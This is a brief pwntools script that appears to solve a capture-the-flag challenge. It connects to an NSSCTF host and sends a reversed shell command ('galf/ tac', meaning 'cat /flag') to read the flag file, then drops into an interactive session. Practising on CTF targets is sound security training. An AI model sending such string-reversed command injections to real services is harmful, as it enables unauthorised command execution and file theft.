from pwn import *
context(log_level = 'debug')

q = remote("node4.anna.nssctf.cn", "27131")

payload = b"galf/ tac"

q.sendline(payload)

q.interactive()